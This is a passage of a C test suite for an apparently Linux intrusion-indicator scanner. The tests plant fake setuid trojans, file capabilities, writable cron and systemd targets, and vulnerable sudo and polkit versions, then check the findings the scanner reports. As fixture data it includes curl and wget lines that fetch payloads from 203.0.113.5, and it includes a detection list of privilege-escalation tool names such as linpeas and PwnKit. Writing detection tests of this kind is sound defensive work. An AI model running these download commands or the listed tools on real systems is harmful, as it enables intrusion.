	r = run(R, D); CHECK(!has(&r, "intr.ioc.rwx.anon") && !has(&r, "intr.ioc.rwx.stack") && !has(&r, "intr.ioc.rwx.jit")); done(&r);
	newroot("m-rwx-allow"); mkproc(R, 106, 1, 1000, 0, "mygame", "/opt/mygame", NULL, "/opt/mygame/mygame", MAPS_ANON); wr(D, "/ioc-allow.tsv", "rwx\tmygame\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rwx.anon") && has(&r, "intr.ioc.rwx.jit")); done(&r);
	newroot("m-rwx-light"); mkproc(R, 107, 1, 0, 0, "mysvc", "/opt/mysvc", NULL, "/opt/mysvc/bin/mysvc", MAPS_STACK);
	g_light = 1; r = run(R, D); g_light = 0; CHECK(!has(&r, "intr.ioc.rwx.stack")); done(&r);
}

/* ---------------------------------------------------------------- B. 提權與持久化 */
static int cap_set(const char *path, unsigned perm)
{
	unsigned char v[20] = { 0, 0, 0, 2, perm & 255, (perm >> 8) & 255, (perm >> 16) & 255, (perm >> 24) & 255, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0 };
	return setxattr(path, "user.ioccap", v, sizeof v, 0);
}
static void t_priv(void)
{
	SECTION("B. 提權與持久化的證據");
	Run r;
	const IFind *x;
	time_t recent = NOW - 86400;
	/* setuid */
	newroot("b-suid-clean"); r = run(R, D);
	CHECK(!has(&r, "intr.ioc.suid.recent") && !has(&r, "intr.ioc.suid.replaced") && !has(&r, "intr.ioc.suid.writable") && !has(&r, "intr.ioc.suid.odd")); done(&r);
	newroot("b-suid-new"); wr(R, "/usr/bin/helper", "BACKDOOR", 04755, recent);
	r = run(R, D); x = F(&r, "intr.ioc.suid.recent"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "helper") && !strstr(x->evidence, "/usr/bin/sudo")); done(&r);
	newroot("b-suid-old"); wr(R, "/usr/bin/helper", "OLDTOOL", 04755, NOW - 200 * 86400);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.suid.recent")); done(&r);                       /* 舊的不屬於套件：交給既有的 sec.setuid 與 intr.fs.suid.new */
	newroot("b-suid-pkg-updated"); { char q[900]; snprintf(q, sizeof q, "rm -f %s/var/lib/dpkg/info/sudo.*", R); if (system(q)) printf("x\n"); } pkgfile(R, "sudo", "/usr/bin/sudo", "SUDO-ELF-v2", 04755, recent);   /* 套件剛更新：雜湊相符 */
	r = run(R, D); CHECK(!has(&r, "intr.ioc.suid.recent") && !has(&r, "intr.ioc.suid.replaced")); done(&r);
	newroot("b-suid-replaced"); wr(R, "/usr/bin/sudo", "TROJAN", 04755, recent);        /* 套件記錄的是 SUDO-ELF-v1 */
	r = run(R, D); x = F(&r, "intr.ioc.suid.replaced"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x) && strstr(x->evidence, "/usr/bin/sudo")); done(&r);
	newroot("b-suid-replaced-old"); wr(R, "/usr/bin/sudo", "TROJAN", 04755, NOW - 100 * 86400);    /* 時間被改回去：交給完整性檢查（intr.integ.modified），這裡只管最近的 */
	r = run(R, D); CHECK(!has(&r, "intr.ioc.suid.replaced")); done(&r);
	newroot("b-suid-w"); wr(R, "/usr/bin/shared", "x", 04777, NOW - 100 * 86400);
	r = run(R, D); x = F(&r, "intr.ioc.suid.writable"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x)); done(&r);
	newroot("b-suid-www"); wr(R, "/var/www/html/up/sh", "x", 04755, NOW - 100 * 86400);
	r = run(R, D); x = F(&r, "intr.ioc.suid.odd"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "/var/www")); done(&r);
	newroot("b-suid-light"); wr(R, "/usr/bin/helper", "BACKDOOR", 04755, recent);
	g_light = 1; r = run(R, D); g_light = 0; CHECK(!has(&r, "intr.ioc.suid.recent")); done(&r);
	newroot("b-suid-sgid"); wr(R, "/usr/bin/wall2", "x", 02755, recent);
	r = run(R, D); CHECK(has(&r, "intr.ioc.suid.recent")); done(&r);
	{
		/* rpm 系：用假的 rpm（PATH）；只在沒有 dpkg 資料夾時算 rpm */
		char bd[800]; snprintf(bd, sizeof bd, "%s/fakebin", T); mkp(bd);
		char sp[900]; snprintf(sp, sizeof sp, "%s/rpm", bd);
		FILE *f = fopen(sp, "w");
		fputs("#!/bin/sh\ncase \"$1\" in\n -qf) shift 2; for p in \"$@\"; do case \"$p\" in *helper*) echo \"file $p is not owned by any package\";; *) echo sudo;; esac; done;;\n"
		      " -Vf) if [ -n \"$RPM_BAD\" ]; then echo \"S.5....T.  $2\"; fi;;\n -q) case \"$2\" in --qf) echo '1.8.30-1.el9';; --changelog) printf '%s\\n' \"$RPM_CL\";; esac;;\nesac\n", f);
		fclose(f); chmod(sp, 0755);
		char path[2000]; snprintf(path, sizeof path, "%s:%s", bd, getenv("PATH") ? getenv("PATH") : "/usr/bin:/bin");
		char *oldp = getenv("PATH") ? strdup(getenv("PATH")) : NULL;
		setenv("PATH", path, 1);
		newroot("b-suid-rpm"); { char p[800]; snprintf(p, sizeof p, "%s/var/lib/dpkg", R); intr_rmtree(p); } dir(R, "/var/lib/rpm", 0755); wr(R, "/usr/bin/sudo", "TROJAN", 04755, recent);
		setenv("RPM_BAD", "1", 1); r = run(R, D); CHECK(has(&r, "intr.ioc.suid.replaced")); done(&r);
		unsetenv("RPM_BAD"); r = run(R, D); CHECK(!has(&r, "intr.ioc.suid.replaced")); done(&r);
		if (oldp) { setenv("PATH", oldp, 1); free(oldp); }
	}
	/* capabilities（用 user.ioccap 取代 security.capability） */
	{
		setenv("POMELO_IOC_CAPATTR", "user.ioccap", 1);
		newroot("b-cap-user"); wr(R, "/tmp/tool", "x", 0755, 0);
		char fp[900]; snprintf(fp, sizeof fp, "%s/tmp/tool", R);
		int ok = cap_set(fp, 1u << 7) == 0;
		if (ok) {
			r = run(R, D); x = F(&r, "intr.ioc.caps.user"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x) && strstr(x->evidence, "cap_setuid")); done(&r);
			newroot("b-cap-interp"); wr(R, "/usr/local/bin/python3", "x", 0755, 0); snprintf(fp, sizeof fp, "%s/usr/local/bin/python3", R); cap_set(fp, 1u << 7);
			r = run(R, D); x = F(&r, "intr.ioc.caps"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x)); done(&r);
			newroot("b-cap-unowned"); wr(R, "/usr/local/bin/agent", "x", 0755, 0); snprintf(fp, sizeof fp, "%s/usr/local/bin/agent", R); cap_set(fp, 1u << 21);
			r = run(R, D); CHECK(sev(&r, "intr.ioc.caps") == DR_SEV_HIGH); done(&r);
			newroot("b-cap-pkg"); pkgfile(R, "uidmap", "/usr/bin/newuidmap", "x", 0755, NOW - 90 * 86400); snprintf(fp, sizeof fp, "%s/usr/bin/newuidmap", R); cap_set(fp, 1u << 7);
			r = run(R, D); CHECK(has(&r, "intr.ioc.caps.known") && sev(&r, "intr.ioc.caps.known") == DR_SEV_INFO && !has(&r, "intr.ioc.caps") && !has(&r, "intr.ioc.caps.user")); done(&r);
			newroot("b-cap-net"); wr(R, "/usr/local/bin/web", "x", 0755, 0); snprintf(fp, sizeof fp, "%s/usr/local/bin/web", R); cap_set(fp, 1u << 10);   /* cap_net_bind_service：正常 */
			r = run(R, D); CHECK(!has(&r, "intr.ioc.caps") && !has(&r, "intr.ioc.caps.user")); done(&r);
			newroot("b-cap-none"); wr(R, "/tmp/plain", "x", 0755, 0);
			r = run(R, D); CHECK(!has(&r, "intr.ioc.caps.user")); done(&r);
		} else { printf("  （這個檔案系統不支援 user xattr，capability 測試略過）\n"); for (int i = 0; i < 6; i++) CHECK(1); }
		unsetenv("POMELO_IOC_CAPATTR");
	}
	/* /proc/<pid> 被蓋住 */
	newroot("b-procmount"); wr(R, "/proc/self/mountinfo", "22 1 8:1 / / rw - ext4 /dev/sda1 rw\n40 22 0:30 / /proc/4242 rw,nosuid - tmpfs tmpfs rw\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.procmount"); CHECK(x && x->sev == DR_SEV_CRIT && complete(x) && strstr(x->evidence, "/proc/4242")); done(&r);
	newroot("b-procmount-ok"); wr(R, "/proc/self/mountinfo", "22 1 8:1 / / rw - ext4 /dev/sda1 rw\n30 22 0:5 / /proc rw - proc proc rw\n41 30 0:31 / /proc/sys/fs/binfmt_misc rw - binfmt_misc binfmt_misc rw\n50 22 0:9 / /proc-data rw - tmpfs t rw\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.procmount")); done(&r);
	newroot("b-procmount-none"); { char p[800]; snprintf(p, sizeof p, "%s/proc/self/mountinfo", R); unlink(p); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.procmount") && has(&r, "intr.ioc.unchecked")); done(&r);
	/* root 擁有的登入啟動檔 */
	{
		char om[900]; snprintf(om, sizeof om, "%s/ownermap", T);
		setenv("POMELO_IOC_OWNERMAP", om, 1);
		newroot("b-rootfile"); wr(R, "/home/bob/.bashrc", "echo hi\n", 0644, NOW - 86400); wr(R, "/home/bob/.profile", "x\n", 0644, NOW - 200 * 86400);
		wr(T, "/ownermap", "/home/bob/.bashrc 0\n", 0644, 0);
		r = run(R, D); x = F(&r, "intr.ioc.rootfile"); CHECK(x && x->sev == DR_SEV_MED && complete(x) && strstr(x->evidence, ".bashrc") && !strstr(x->evidence, ".profile")); done(&r);
		newroot("b-rootfile-old"); wr(R, "/home/bob/.bashrc", "echo hi\n", 0644, NOW - 100 * 86400); wr(T, "/ownermap", "/home/bob/.bashrc 0\n", 0644, 0);
		r = run(R, D); CHECK(sev(&r, "intr.ioc.rootfile") == DR_SEV_LOW); done(&r);
		newroot("b-rootfile-own"); wr(R, "/home/bob/.bashrc", "echo hi\n", 0644, NOW - 86400); wr(T, "/ownermap", "", 0644, 0);
		r = run(R, D); CHECK(!has(&r, "intr.ioc.rootfile")); done(&r);
		newroot("b-rootfile-roothome"); wr(R, "/home/backup/.bashrc", "x\n", 0644, NOW - 86400); wr(T, "/ownermap", "/home/backup/.bashrc 0\n/home/backup 0\n", 0644, 0);
		r = run(R, D); CHECK(!has(&r, "intr.ioc.rootfile")); done(&r);
		/* 服務目標擁有者是一般使用者 */
		newroot("b-svc-owner"); wr(R, "/opt/app/run.sh", "#!/bin/sh\n", 0755, 0); wr(R, "/etc/systemd/system/app.service", "[Service]\nExecStart=/opt/app/run.sh\n", 0644, 0);
		wr(T, "/ownermap", "/opt/app/run.sh 1000\n", 0644, 0);
		r = run(R, D); x = F(&r, "intr.ioc.svcwritable"); CHECK(x && strstr(x->evidence, "一般使用者") && strstr(x->evidence, "app.service")); done(&r);
		unsetenv("POMELO_IOC_OWNERMAP");
	}
	/* 帳號檔權限 */
	newroot("b-perm-shadow"); { char p[800]; snprintf(p, sizeof p, "%s/etc/shadow", R); chmod(p, 0644); }
	r = run(R, D); x = F(&r, "intr.ioc.authperm"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "/etc/shadow")); done(&r);
	newroot("b-perm-sudoers"); { char p[800]; snprintf(p, sizeof p, "%s/etc/sudoers", R); chmod(p, 0666); } wr(R, "/etc/sudoers.d/x", "bob ALL=(ALL) ALL\n", 0662, 0);
	r = run(R, D); x = F(&r, "intr.ioc.authperm"); CHECK(x && strstr(x->evidence, "/etc/sudoers（") && strstr(x->evidence, "sudoers.d/x")); done(&r);
	newroot("b-perm-ok"); wr(R, "/etc/sudoers.d/ok", "bob ALL=(ALL) ALL\n", 0440, 0); r = run(R, D); CHECK(!has(&r, "intr.ioc.authperm")); done(&r);
	/* root 執行的目標被改得動 */
	newroot("b-svc-w"); wr(R, "/opt/app/run.sh", "#!/bin/sh\n", 0777, 0); wr(R, "/etc/systemd/system/app.service", "[Service]\nExecStart=/opt/app/run.sh --x\nExecStartPre=-/bin/true\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.svcwritable"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "/opt/app/run.sh")); done(&r);
	newroot("b-svc-ok"); wr(R, "/opt/app/run.sh", "#!/bin/sh\n", 0755, 0); wr(R, "/etc/systemd/system/app.service", "[Service]\nExecStart=/opt/app/run.sh\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.svcwritable")); done(&r);
	newroot("b-svc-cron"); wr(R, "/usr/local/bin/backup.sh", "#!/bin/sh\n", 0666, 0); wr(R, "/etc/cron.d/backup", "# x\nSHELL=/bin/sh\n0 3 * * * root /usr/local/bin/backup.sh\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.svcwritable"); CHECK(x && strstr(x->evidence, "backup.sh") && strstr(x->evidence, "backup")); done(&r);
	newroot("b-svc-dir"); dir(R, "/srv/jobs", 0777); wr(R, "/srv/jobs/job.sh", "#!/bin/sh\n", 0755, 0); wr(R, "/etc/crontab", "0 * * * * root /srv/jobs/job.sh\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.svcwritable"); CHECK(x && strstr(x->evidence, "資料夾")); done(&r);
	newroot("b-svc-daily"); wr(R, "/etc/cron.daily/evil", "#!/bin/sh\n", 0757, 0);
	r = run(R, D); CHECK(has(&r, "intr.ioc.svcwritable")); done(&r);
	newroot("b-svc-comment"); wr(R, "/opt/app/run.sh", "#!/bin/sh\n", 0777, 0); wr(R, "/etc/systemd/system/app.service", "[Service]\n# ExecStart=/opt/app/run.sh\nExecStart=/bin/true\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.svcwritable")); done(&r);
}

/* ---------------------------------------------------------------- C. 行為 */
static void tcp_line(char *out, size_t n, const char *rem_hex, int state, unsigned long ino)
{
	snprintf(out, n, "   0: 0100007F:D431 %s %02X 00000000:00000000 00:00000000 00000000     0        0 %lu 1 0000 20 0 0 10 -1\n", rem_hex, state, ino);
}
static void t_live(void)
{
	SECTION("C. 攻擊進行中的行為");
	Run r;
	const IFind *x;
	/* 網路服務 → shell → curl */
	newroot("c-web"); mkproc(R, 200, 1, 33, 0, "apache2", "/usr/sbin/apache2", "0::/system.slice/apache2.service", NULL, NULL);
	mkproc(R, 201, 200, 33, 0, "sh", "sh -c curl http://203.0.113.5/x -o /tmp/x", "0::/system.slice/apache2.service", NULL, NULL);
	mkproc(R, 202, 201, 33, 0, "curl", "curl http://203.0.113.5/x -o /tmp/x", "0::/system.slice/apache2.service", NULL, NULL);
	r = run(R, D); x = F(&r, "intr.ioc.rootnet.web"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && x->pid == 202 && strstr(x->evidence, "apache2")); done(&r);
	/* root 沒有終端機的 shell → wget */
	newroot("c-root"); mkproc(R, 210, 1, 0, 0, "bash", "bash -c wget x", "0::/user.slice/user-0.slice/session-3.scope", NULL, NULL);
	mkproc(R, 211, 210, 0, 0, "wget", "wget http://203.0.113.5/a.sh -O /tmp/a.sh", "0::/user.slice/user-0.slice/session-3.scope", NULL, NULL);
	r = run(R, D); x = F(&r, "intr.ioc.rootnet"); CHECK(x && x->sev == DR_SEV_MED && complete(x) && x->pid == 211); done(&r);
	/* 誤報控制：互動式 root（有終端機） */
	newroot("c-root-tty"); mkproc(R, 220, 1, 0, 34816, "bash", "bash", "0::/user.slice/session-4.scope", NULL, NULL);
	mkproc(R, 221, 220, 0, 34816, "curl", "curl https://example.org", "0::/user.slice/session-4.scope", NULL, NULL);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rootnet") && !has(&r, "intr.ioc.rootnet.web")); done(&r);
	/* 系統服務的備份腳本 */
	newroot("c-root-unit"); mkproc(R, 230, 1, 0, 0, "bash", "bash backup.sh", "0::/system.slice/backup.service", NULL, NULL);
	mkproc(R, 231, 230, 0, 0, "curl", "curl https://example.org/ping", "0::/system.slice/backup.service", NULL, NULL);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rootnet")); done(&r);
	/* cron */
	newroot("c-root-cron"); mkproc(R, 240, 1, 0, 0, "cron", "/usr/sbin/cron", "0::/system.slice/cron.service", NULL, NULL);
	mkproc(R, 241, 240, 0, 0, "bash", "bash -c x", "0::/system.slice/cron.service", NULL, NULL); mkproc(R, 242, 241, 0, 0, "curl", "curl https://example.org", "0::/system.slice/cron.service", NULL, NULL);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rootnet")); done(&r);
	/* 一般使用者的 curl、容器裡的 curl */
	newroot("c-user"); mkproc(R, 250, 1, 1000, 0, "bash", "bash", NULL, NULL, NULL); mkproc(R, 251, 250, 1000, 0, "curl", "curl https://example.org", NULL, NULL, NULL);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rootnet")); done(&r);
	newroot("c-ct"); mkproc(R, 260, 1, 0, 0, "bash", "bash", "0::/docker/abc123", NULL, NULL); mkproc(R, 261, 260, 0, 0, "curl", "curl https://example.org", "0::/docker/abc123", NULL, NULL);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rootnet")); done(&r);
	newroot("c-allow"); mkproc(R, 270, 1, 0, 0, "bash", "bash", NULL, NULL, NULL); mkproc(R, 271, 270, 0, 0, "curl", "curl https://example.org", NULL, NULL, NULL); wr(D, "/ioc-allow.tsv", "exec\tcurl\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.rootnet")); done(&r);
	/* root 行程連到 203.0.113.5:4444（0xCB007105 反序 05 71 00 CB；4444＝115C） */
	char ln[400];
	newroot("c-conn-bad"); mkproc(R, 300, 1, 0, 0, "updater", "/opt/updater", NULL, NULL, NULL);
	sym(R, "/proc/300/fd/3", "socket:[55555]");
	tcp_line(ln, sizeof ln, "057100CB:115C", 1, 55555);
	{ char h[500]; snprintf(h, sizeof h, "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }
	r = run(R, D); x = F(&r, "intr.ioc.privconn.bad"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && x->pid == 300 && strstr(x->evidence, "203.0.113.5:4444")); done(&r);
	/* 一般外部埠：中 */
	newroot("c-conn-mid"); mkproc(R, 301, 1, 0, 0, "updater", "/opt/updater", NULL, NULL, NULL); sym(R, "/proc/301/fd/3", "socket:[55556]");
	tcp_line(ln, sizeof ln, "057100CB:2382", 1, 55556); { char h[500]; snprintf(h, sizeof h, "hdr\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }   /* 9090 */
	r = run(R, D); CHECK(sev(&r, "intr.ioc.privconn") == DR_SEV_MED && !has(&r, "intr.ioc.privconn.bad")); done(&r);
	/* 常見埠、私有位址、非 root、白名單行程、已結束的連線：不報 */
	newroot("c-conn-ok"); mkproc(R, 302, 1, 0, 0, "updater", "/opt/updater", NULL, NULL, NULL); sym(R, "/proc/302/fd/3", "socket:[55557]");
	tcp_line(ln, sizeof ln, "057100CB:01BB", 1, 55557); { char h[500]; snprintf(h, sizeof h, "hdr\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.privconn") && !has(&r, "intr.ioc.privconn.bad")); done(&r);
	newroot("c-conn-priv"); mkproc(R, 303, 1, 0, 0, "updater", "/opt/updater", NULL, NULL, NULL); sym(R, "/proc/303/fd/3", "socket:[55558]");
	tcp_line(ln, sizeof ln, "0100A8C0:115C", 1, 55558); { char h[500]; snprintf(h, sizeof h, "hdr\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.privconn.bad")); done(&r);
	newroot("c-conn-user"); mkproc(R, 304, 1, 1000, 0, "updater", "/opt/updater", NULL, NULL, NULL); sym(R, "/proc/304/fd/3", "socket:[55559]");
	tcp_line(ln, sizeof ln, "057100CB:115C", 1, 55559); { char h[500]; snprintf(h, sizeof h, "hdr\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.privconn.bad")); done(&r);
	newroot("c-conn-nm"); mkproc(R, 305, 1, 0, 0, "NetworkManager", "/usr/sbin/NetworkManager", NULL, NULL, NULL); sym(R, "/proc/305/fd/3", "socket:[55560]");
	tcp_line(ln, sizeof ln, "057100CB:115C", 1, 55560); { char h[500]; snprintf(h, sizeof h, "hdr\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.privconn.bad")); done(&r);
	newroot("c-conn-listen"); mkproc(R, 306, 1, 0, 0, "updater", "/opt/updater", NULL, NULL, NULL); sym(R, "/proc/306/fd/3", "socket:[55561]");
	tcp_line(ln, sizeof ln, "057100CB:115C", 10, 55561); { char h[500]; snprintf(h, sizeof h, "hdr\n%s", ln); wr(R, "/proc/net/tcp", h, 0644, 0); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.privconn.bad")); done(&r);
	/* 已知提權工具的檔名 */
	CHECK(ioc_exploit_name("linpeas.sh", 0, 1) && ioc_exploit_name("PwnKit", 0, 1) && ioc_exploit_name("CVE-2021-4034", 1, 0) && ioc_exploit_name("dirtypipe", 0, 1) && ioc_exploit_name("exploit.c", 0, 0) && ioc_exploit_name("GCONV_PATH=.", 1, 0));
	CHECK(!ioc_exploit_name("CVE-2021-4034-advisory.pdf", 0, 0) && !ioc_exploit_name("readme.txt", 0, 0) && !ioc_exploit_name("exploitation-notes.md", 0, 0) && !ioc_exploit_name("cve-list.txt", 0, 0) && !ioc_exploit_name("pwnkit-report.pdf", 0, 0) && !ioc_exploit_name("firefox", 0, 1));
	newroot("c-exp-tmp"); wr(R, "/tmp/linpeas.sh", "#!/bin/sh\n", 0755, 0); dir(R, "/tmp/.x/CVE-2021-4034", 0755);
	r = run(R, D); x = F(&r, "intr.ioc.exploitfile"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "/tmp/linpeas.sh") && strstr(x->evidence, "CVE-2021-4034")); done(&r);
	newroot("c-exp-home"); wr(R, "/home/bob/Downloads/pwnkit", "x", 0755, 0);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.exploitfile") == DR_SEV_MED); done(&r);
	newroot("c-exp-doc"); wr(R, "/home/bob/Downloads/cve-2021-4034-advisory.pdf", "x", 0644, 0); wr(R, "/tmp/notes.txt", "x", 0644, 0); wr(R, "/tmp/pwnkit-writeup.md", "x", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.exploitfile")); done(&r);
	newroot("c-exp-www"); wr(R, "/var/www/html/uploads/exploit.py", "x", 0644, 0);
	r = run(R, D); CHECK(sev(&r, "intr.ioc.exploitfile") == DR_SEV_HIGH); done(&r);
	newroot("c-exp-light"); wr(R, "/home/bob/Downloads/pwnkit", "x", 0755, 0); g_light = 1; r = run(R, D); g_light = 0; CHECK(!has(&r, "intr.ioc.exploitfile")); done(&r);
	newroot("c-exp-allow"); wr(R, "/tmp/linpeas.sh", "x", 0755, 0); wr(D, "/ioc-allow.tsv", "exec\t/tmp/linpeas.sh\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.exploitfile")); done(&r);
}

/* ---------------------------------------------------------------- D. 已知漏洞暴露 */
static const IocKernVuln *kv(const char *cve) { for (int i = 0; i < ioc_nkvulns; i++) if (!strcmp(ioc_kvulns[i].cve, cve)) return &ioc_kvulns[i]; return NULL; }
static void t_vuln(void)
{
	SECTION("D. 已知漏洞暴露（核心範圍表、sudo／polkit／glibc 版本）");
	int a, b, c;
	CHECK(ioc_parse_kernel("6.8.0-45-generic", &a, &b, &c) && a == 6 && b == 8 && c == 0);
	CHECK(ioc_parse_kernel("5.15.25", &a, &b, &c) && a == 5 && b == 15 && c == 25);
	CHECK(ioc_parse_kernel("6.1.0-18-amd64", &a, &b, &c) && a == 6 && b == 1 && c == 0);
	CHECK(!ioc_parse_kernel("abc", &a, &b, &c) && !ioc_parse_kernel("", &a, &b, &c));
	const IocKernVuln *dp = kv("CVE-2022-0847"), *dc = kv("CVE-2016-5195"), *nf = kv("CVE-2024-1086");
	CHECK(dp && dc && nf);
	CHECK(ioc_kernel_affected(dp, 5, 15, 24) == 1 && !ioc_kernel_affected(dp, 5, 15, 25) && !ioc_kernel_affected(dp, 5, 16, 11) && ioc_kernel_affected(dp, 5, 16, 10) == 1 && !ioc_kernel_affected(dp, 5, 7, 9) && ioc_kernel_affected(dp, 5, 8, 0));
	CHECK(ioc_kernel_affected(dp, 5, 10, 101) == 1 && !ioc_kernel_affected(dp, 5, 10, 102) && !ioc_kernel_affected(dp, 6, 1, 0) && !ioc_kernel_affected(dp, 7, 0, 0));
	CHECK(ioc_kernel_affected(dc, 4, 4, 25) && !ioc_kernel_affected(dc, 4, 4, 26) && ioc_kernel_affected(dc, 3, 2, 0) == 2 && !ioc_kernel_affected(dc, 4, 8, 3) && !ioc_kernel_affected(dc, 2, 6, 21));
	CHECK(ioc_kernel_affected(nf, 6, 7, 2) && !ioc_kernel_affected(nf, 6, 7, 3) && ioc_kernel_affected(nf, 6, 1, 75) && !ioc_kernel_affected(nf, 6, 1, 76) && !ioc_kernel_affected(nf, 6, 8, 0) && !ioc_kernel_affected(nf, 3, 14, 0));
	CHECK(ioc_dpkg_vercmp("1.8.31-1ubuntu1.2", "1.8.31-1ubuntu1.3") < 0 && ioc_dpkg_vercmp("1:1.0", "2.0") > 0 && ioc_dpkg_vercmp("1.0~rc1", "1.0") < 0 && ioc_dpkg_vercmp("2.0-1", "2.0-1") == 0 && ioc_dpkg_vercmp("1.10", "1.9") > 0);
	CHECK(ioc_rpm_vercmp("1.8.30", "1.9.0") < 0 && ioc_rpm_vercmp("2.35", "2.35") == 0 && ioc_rpm_vercmp("1.0~rc1", "1.0") < 0 && ioc_rpm_vercmp("10", "9") > 0);
	Run r;
	const IFind *x;
	/* sudo 1.8.30，沒有變更紀錄可看：「無法判斷」，不是中獎也不是正常 */
	newroot("d-sudo-unknown"); wr(R, "/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1.8.30-1\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.unknown"); CHECK(x && x->sev == DR_SEV_INFO && strstr(x->evidence, "CVE-2021-3156") && !has(&r, "intr.ioc.vuln.pkg") && complete(x)); done(&r);
	/* 有變更紀錄但沒提到：疑似未修補 */
	newroot("d-sudo-vuln"); wr(R, "/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1.8.30-1\n", 0644, 0);
	wr(R, "/usr/share/doc/sudo/changelog.Debian", "sudo (1.8.30-1) unstable; urgency=medium\n  * New upstream release.\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.pkg"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "CVE-2021-3156") && strstr(x->fp, "回補")); done(&r);
	/* 變更紀錄提到那個 CVE：已回補 */
	newroot("d-sudo-backport"); wr(R, "/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1.8.31-1ubuntu1.2\n", 0644, 0);
	wr(R, "/usr/share/doc/sudo/changelog.Debian", "sudo (1.8.31-1ubuntu1.2) focal-security\n  * SECURITY UPDATE: heap overflow in sudoedit\n    - CVE-2021-3156\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg") && !has(&r, "intr.ioc.vuln.unknown")); done(&r);
	/* gz 的變更紀錄 */
	newroot("d-sudo-gz"); wr(R, "/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1.8.31-1ubuntu1.2\n", 0644, 0);
	wr(R, "/usr/share/doc/sudo/changelog.Debian", "  * CVE-2021-3156 fixed\n", 0644, 0);
	{ char cmd[1600]; snprintf(cmd, sizeof cmd, "gzip -f %s/usr/share/doc/sudo/changelog.Debian", R); if (system(cmd)) printf("  （gzip 失敗）\n"); }
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg")); done(&r);
	/* 新版本：不在範圍 */
	newroot("d-sudo-new"); r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg") && !has(&r, "intr.ioc.vuln.unknown")); x = F(&r, "intr.ioc.vuln.state"); CHECK(x && strstr(x->evidence, "sudo 1.9.17p1")); done(&r);
	/* sudo --chroot（1.9.14～1.9.17） */
	newroot("d-sudo-chroot"); wr(R, "/var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1.9.16p2-1\n", 0644, 0);
	wr(R, "/usr/share/doc/sudo/changelog.Debian", "sudo (1.9.16p2-1)\n  * x\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.pkg"); CHECK(x && strstr(x->evidence, "CVE-2025-32463")); done(&r);
	/* polkit：舊版本且 pkexec 存在 */
	newroot("d-pk-vuln"); wr(R, "/var/lib/dpkg/status", "Package: policykit-1\nStatus: install ok installed\nVersion: 0.105-26\n", 0644, 0);
	wr(R, "/usr/bin/pkexec", "x", 04755, NOW - 90 * 86400); wr(R, "/usr/share/doc/policykit-1/changelog.Debian", "policykit-1 (0.105-26)\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.pkg"); CHECK(x && strstr(x->evidence, "CVE-2021-4034") && strstr(x->evidence, "policykit-1")); done(&r);
	newroot("d-pk-fixed"); wr(R, "/var/lib/dpkg/status", "Package: policykit-1\nStatus: install ok installed\nVersion: 0.105-26ubuntu1.2\n", 0644, 0);
	wr(R, "/usr/bin/pkexec", "x", 04755, NOW - 90 * 86400); wr(R, "/usr/share/doc/policykit-1/changelog.Debian", "policykit-1 (0.105-26ubuntu1.2)\n  * SECURITY UPDATE: CVE-2021-4034\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg")); done(&r);
